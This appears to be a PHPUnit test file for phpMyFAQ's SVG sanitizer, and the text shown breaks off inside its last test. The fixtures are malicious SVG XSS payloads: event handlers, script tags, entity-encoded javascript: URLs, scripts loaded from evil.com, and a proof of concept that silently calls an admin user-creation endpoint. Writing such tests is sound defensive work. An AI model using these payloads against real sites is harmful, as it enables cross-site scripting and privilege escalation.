<?php

/**
 * SVG Sanitizer Regex Test
 *
 * This Source Code Form is subject to the terms of the Mozilla Public License,
 * v. 2.0. If a copy of the MPL was not distributed with this file, You can
 * obtain one at https://mozilla.org/MPL/2.0/.
 *
 * @package   phpMyFAQ
 * @author    Thorsten Rinne <thorsten@phpmyfaq.de>
 * @copyright 2026-2027 phpMyFAQ Team
 * @license   https://www.mozilla.org/MPL/2.0/ Mozilla Public License Version 2.0
 * @link      https://www.phpmyfaq.de
 * @since     2026-01-15
 */

declare(strict_types=1);

namespace phpMyFAQ\Helper;

use PHPUnit\Framework\TestCase;

class SvgSanitizerTest extends TestCase
{
    private SvgSanitizer $sanitizer;
    private string $testDir;

    protected function setUp(): void
    {
        $this->sanitizer = new SvgSanitizer();
        $this->testDir = sys_get_temp_dir() . '/svg_regex_test_' . uniqid();
        mkdir($this->testDir);
    }

    protected function tearDown(): void
    {
        // Clean up test files
        if (is_dir($this->testDir)) {
            $files = glob($this->testDir . '/*');
            foreach ($files as $file) {
                if (is_file($file)) {
                    unlink($file);
                }
            }
            rmdir($this->testDir);
        }
    }

    public function testIsSafeReturnsTrueForSafeSvg(): void
    {
        $safeSvg = <<<SVG
            <?xml version="1.0" encoding="UTF-8"?>
            <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <rect x="10" y="10" width="20" height="20" fill="red"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSvgWithOnload(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSvgWithScript(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <script>alert('XSS')</script>
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_script.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSvgWithForeignObject(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <foreignObject width="100" height="100">
                    <body xmlns="http://www.w3.org/1999/xhtml">
                        <script>alert('XSS')</script>
                    </body>
                </foreignObject>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_foreign.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSvgWithJavascriptUrl(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <a xlink:href="javascript:alert('XSS')">
                    <circle cx="50" cy="50" r="40" fill="blue"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_javascript.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEntityEncodedJavascriptUrl(): void
    {
        // Key bypass: &#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58; decodes to "javascript:"
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(document.domain)">
                <text x="20" y="50" font-size="16" fill="red">Click for XSS</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_entity_encoded.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForHexEncodedJavascriptUrl(): void
    {
        // Hex entity bypass: &#x6A;&#x61;&#x76;&#x61;... → javascript:
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">
              <a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)">
                <text x="20" y="50">Click</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_hex_encoded.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForAnimateElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <animate attributeName="href" values="javascript:alert(1)" />
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_animate.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSetElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <set attributeName="onload" to="alert(1)" />
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_set.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForUseElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <use xlink:href="data:image/svg+xml;base64,PHN2Zz4..." />
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_use.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForPrivilegeEscalationPoC(): void
    {
        // Exact PoC from vulnerability report
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 300">
              <rect width="500" height="300" fill="#f8f9fa"/>
              <text x="250" y="100" text-anchor="middle" font-size="22" fill="#333">System Notice</text>
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;fetch('/admin/api/user/add')">
                <rect x="150" y="170" width="200" height="50" rx="8" fill="#0d6efd"/>
                <text x="250" y="200" text-anchor="middle" font-size="16" fill="white">View Update</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/privilege_escalation.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRemovesScriptTags(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <script>alert('XSS')</script>
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/to_sanitize_script.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('script', $sanitizedContent);
        $this->assertStringNotContainsString('alert', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesEventHandlers(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
                <circle cx="50" cy="50" r="40" fill="blue" onclick="alert('click')"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/to_sanitize_events.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('onload', $sanitizedContent);
        $this->assertStringNotContainsString('onclick', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesForeignObject(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" fill="blue"/>
                <foreignObject width="100" height="100">
                    <body xmlns="http://www.w3.org/1999/xhtml">
                        <div>content</div>
                    </body>
                </foreignObject>
            </svg>
            SVG;

        $filePath = $this->testDir . '/to_sanitize_foreign.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('foreignObject', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesJavascriptUrls(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <a xlink:href="javascript:alert('XSS')">
                    <circle cx="50" cy="50" r="40" fill="blue"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/to_sanitize_js_url.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('javascript:', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesEntityEncodedJavascriptUrls(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(document.domain)">
                <text x="20" y="50" font-size="16" fill="red">Click for XSS</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/to_sanitize_entity_js.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('javascript', $sanitizedContent);
        $this->assertStringContainsString('text', $sanitizedContent);
    }

    public function testSanitizePreservesSafeContent(): void
    {
        $safeSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" viewBox="0 0 100 100">
                <circle cx="50" cy="50" r="40" fill="blue" stroke="red" stroke-width="2"/>
                <rect x="10" y="10" width="30" height="30" fill="green" opacity="0.5"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/safe_content.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringContainsString('width="100"', $sanitizedContent);
        $this->assertStringContainsString('fill="blue"', $sanitizedContent);
        $this->assertStringContainsString('stroke="red"', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
        $this->assertStringContainsString('rect', $sanitizedContent);
    }

    public function testSanitizeReturnsFalseForNonExistentFile(): void
    {
        $this->assertFalse($this->sanitizer->sanitize($this->testDir . '/nonexistent.svg'));
    }

    public function testIsSafeReturnsFalseForNonExistentFile(): void
    {
        $this->assertFalse($this->sanitizer->isSafe($this->testDir . '/nonexistent.svg'));
    }

    public function testSanitizeReturnsFalseForUnreadableFile(): void
    {
        $filePath = $this->createUnreadableSvgFile();

        $this->assertFalse(@$this->sanitizer->sanitize($filePath));
    }

    public function testIsSafeReturnsFalseForUnreadableFile(): void
    {
        $filePath = $this->createUnreadableSvgFile();

        $this->assertFalse(@$this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeReturnsFalseWhenNoSvgRootSurvivesTheCleanup(): void
    {
        $filePath = $this->testDir . '/script-only.svg';
        file_put_contents($filePath, '<script><svg xmlns="http://www.w3.org/2000/svg"></svg></script>');

        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, '<script><svg xmlns="http://www.w3.org/2000/svg"></svg></script>');
    }

    public function testSanitizeKeepsDeeplyEncodedPayloadAsInertText(): void
    {
        // Twelve entity layers exceed the decoder's ten passes. The sanitizer no longer writes
        // entity-decoded text back, so the payload keeps every layer and stays character data.
        $payload = '<script>alert(1)</script>';
        for ($layer = 0; $layer < 12; ++$layer) {
            $payload = htmlspecialchars($payload, ENT_QUOTES, 'UTF-8');
        }

        $filePath = $this->testDir . '/deeply-encoded.svg';
        file_put_contents($filePath, '<svg xmlns="http://www.w3.org/2000/svg"><text>' . $payload . '</text></svg>');

        $this->assertTrue($this->sanitizer->sanitize($filePath));
        $this->assertStringContainsString('<text>' . $payload . '</text>', (string) file_get_contents($filePath));
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    private function createUnreadableSvgFile(): string
    {
        $filePath = $this->testDir . '/unreadable.svg';
        file_put_contents($filePath, '<svg xmlns="http://www.w3.org/2000/svg"></svg>');
        chmod($filePath, 0o000);

        if (@file_get_contents($filePath) !== false) {
            chmod($filePath, 0o644);
            $this->markTestSkipped('File permissions are not enforced for the current user (running as root).');
        }

        return $filePath;
    }

    public function testSanitizeReturnsFalseForNonSvgContent(): void
    {
        $filePath = $this->testDir . '/plain.txt';
        file_put_contents($filePath, 'plain text content');

        $this->assertFalse($this->sanitizer->sanitize($filePath));
    }

    public function testSanitizeRemovesCSSExpressions(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" style="fill: expression(alert('XSS'))"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_css.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('expression(', $sanitizedContent);
        $this->assertStringContainsString('circle', $sanitizedContent);
    }

    public function testSanitizeRemovesDataTextHtmlUrls(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <image xlink:href="data:text/html,%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_data_url.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('data:text/html', $sanitizedContent);
    }

    public function testDetectIssuesReturnsEmptyForSafeSvg(): void
    {
        $safeSvg = '<svg><circle cx="50" cy="50" r="40"/></svg>';
        $issues = $this->sanitizer->detectIssues($safeSvg);
        $this->assertEmpty($issues);
    }

    public function testDetectIssuesReturnsProblemsForMaliciousSvg(): void
    {
        $maliciousSvg = '<svg onload="alert(1)"><script>bad()</script></svg>';
        $issues = $this->sanitizer->detectIssues($maliciousSvg);
        $this->assertNotEmpty($issues);
        $this->assertGreaterThanOrEqual(2, count($issues)); // Should detect both onload and script
    }

    public function testShouldRejectReturnsTrueForMaliciousSvg(): void
    {
        $maliciousSvg = '<svg onload="alert(1)"><circle/></svg>';
        $filePath = $this->testDir . '/reject_test.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->shouldReject($filePath));
    }

    public function testShouldRejectReturnsFalseForSafeSvg(): void
    {
        $safeSvg = '<svg><circle cx="50" cy="50" r="40"/></svg>';
        $filePath = $this->testDir . '/accept_test.svg';
        file_put_contents($filePath, $safeSvg);

        $this->assertFalse($this->sanitizer->shouldReject($filePath));
    }

    public function testIsSafeReturnsFalseForDoubleEncodedEntities(): void
    {
        // Double-encoded: &#38;#106; → &#106; → j (after two decode rounds)
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&#38;#106;&#38;#97;&#38;#118;&#38;#97;&#38;#115;&#38;#99;&#38;#114;&#38;#105;&#38;#112;&#38;#116;&#38;#58;alert(1)">
                <text x="20" y="50">Click</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_double_encoded.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForVbscriptUrl(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <a href="vbscript:MsgBox('XSS')">
                    <circle cx="50" cy="50" r="40" fill="blue"/>
                </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/malicious_vbscript.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Encoding bypass attack vectors
    // =========================================================================

    public function testIsSafeReturnsFalseForMixedDecimalAndHexEntities(): void
    {
        // Mix of decimal &#106; and hex &#x61; entities spelling "javascript:"
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&#106;&#x61;&#118;&#x61;&#115;&#x63;&#114;&#x69;&#112;&#x74;&#58;alert(1)">
                <text x="10" y="20">Click</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/mixed_entities.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForUppercaseHexEntities(): void
    {
        // Uppercase hex: &#x4A;&#x41;&#x56;... → JAVASCRIPT:
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&#x4A;&#x41;&#x56;&#x41;&#x53;&#x43;&#x52;&#x49;&#x50;&#x54;&#x3A;alert(1)">
                <text x="10" y="20">Click</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/upper_hex_entities.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEntityEncodedScriptTag(): void
    {
        // &#60; = < and &#62; = > encoding the script tags themselves
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
                &#60;script&#62;alert('XSS')&#60;/script&#62;
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/entity_script_tag.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEntityEncodedOnloadAttribute(): void
    {
        // Entity-encode the event handler name and value
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" &#111;&#110;&#108;&#111;&#97;&#100;="alert(1)">
                <circle cx="50" cy="50" r="40" fill="blue"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/entity_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForTripleEncodedEntities(): void
    {
        // Triple-encoded: &amp;amp;#106; → &amp;#106; → &#106; → j
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&amp;amp;#106;&amp;amp;#97;&amp;amp;#118;&amp;amp;#97;&amp;amp;#115;&amp;amp;#99;&amp;amp;#114;&amp;amp;#105;&amp;amp;#112;&amp;amp;#116;&amp;amp;#58;alert(1)">
                <text x="10" y="20">Click</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/triple_encoded.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEntityEncodedVbscript(): void
    {
        // &#118;&#98;&#115;&#99;&#114;&#105;&#112;&#116;&#58; = vbscript:
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg">
              <a href="&#118;&#98;&#115;&#99;&#114;&#105;&#112;&#116;&#58;MsgBox('XSS')">
                <circle cx="50" cy="50" r="40"/>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/entity_vbscript.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEntityEncodedDataUri(): void
    {
        // &#100;&#97;&#116;&#97;&#58; = data:
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
              <a xlink:href="&#100;&#97;&#116;&#97;&#58;text/html,<script>alert(1)</script>">
                <circle cx="50" cy="50" r="40"/>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/entity_data_uri.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Event handler attack vectors
    // =========================================================================

    public function testIsSafeReturnsFalseForOnErrorHandler(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <image onerror="alert('XSS')" xlink:href="invalid"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/onerror.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForOnMouseOverHandler(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" onmouseover="alert('XSS')"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/onmouseover.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForOnFocusHandler(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <rect x="0" y="0" width="100" height="100" onfocus="alert('XSS')" tabindex="0"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/onfocus.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForOnClickHandler(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <rect x="0" y="0" width="100" height="100" onclick="alert('XSS')"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/onclick.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForOnBeginHandler(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <rect x="0" y="0" width="100" height="100" onbegin="alert('XSS')"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/onbegin.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEventHandlerWithoutQuotes(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" onload=alert(1)/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/event_no_quotes.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEventHandlerWithSingleQuotes(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40" onload='alert(document.cookie)'/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/event_single_quotes.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Script tag variations
    // =========================================================================

    public function testIsSafeReturnsFalseForSelfClosingScript(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <script/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/self_closing_script.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForScriptWithTypeAttribute(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <script type="text/javascript">alert('XSS')</script>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/script_with_type.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForScriptWithXlinkHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <script xlink:href="https://evil.com/xss.js"></script>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/script_xlink.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForScriptWithHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <script href="https://evil.com/xss.js"></script>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/script_href.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForMixedCaseScriptTag(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <ScRiPt>alert('XSS')</ScRiPt>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/mixed_case_script.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForScriptInCdata(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <circle cx="50" cy="50" r="40"/>
                <![CDATA[<script>alert('XSS')</script>]]>
            </svg>
            SVG;

        $filePath = $this->testDir . '/script_cdata.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // Dangerous elements: animate, set, use, foreignObject variants
    // =========================================================================

    public function testIsSafeReturnsFalseForAnimateMotionElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <animateMotion path="M 0 0 L 100 100" dur="1s"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/animate_motion.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForAnimateTransformElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <rect width="100" height="100">
                    <animateTransform attributeName="transform" type="rotate" values="0;360" dur="1s"/>
                </rect>
            </svg>
            SVG;

        $filePath = $this->testDir . '/animate_transform.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForUseElementWithJavascriptHref(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <use href="javascript:alert(1)"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/use_js_href.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForUseWithExternalSvgReference(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
                <use xlink:href="https://evil.com/malicious.svg#payload"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/use_external_ref.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForHandlerElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <handler type="text/javascript">alert('XSS')</handler>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/handler_element.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForListenerElement(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <listener event="click" handler="#myHandler"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/listener_element.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForForeignObjectSelfClosing(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <foreignObject width="100" height="100"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/foreign_self_closing.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    // =========================================================================
    // HTML injection elements in SVG context
    // =========================================================================

    public function testIsSafeReturnsFalseForIframeInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <iframe src="https://evil.com"></iframe>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

        $filePath = $this->testDir . '/iframe_in_svg.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForEmbedInSvg(): void
    {
        $maliciousSvg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg">
                <embed src="https://evil.com/flash.swf" type="application/x-shockwave-flash"/>
                <circle cx="50" cy="50" r="40"/>
            </svg>
            SVG;

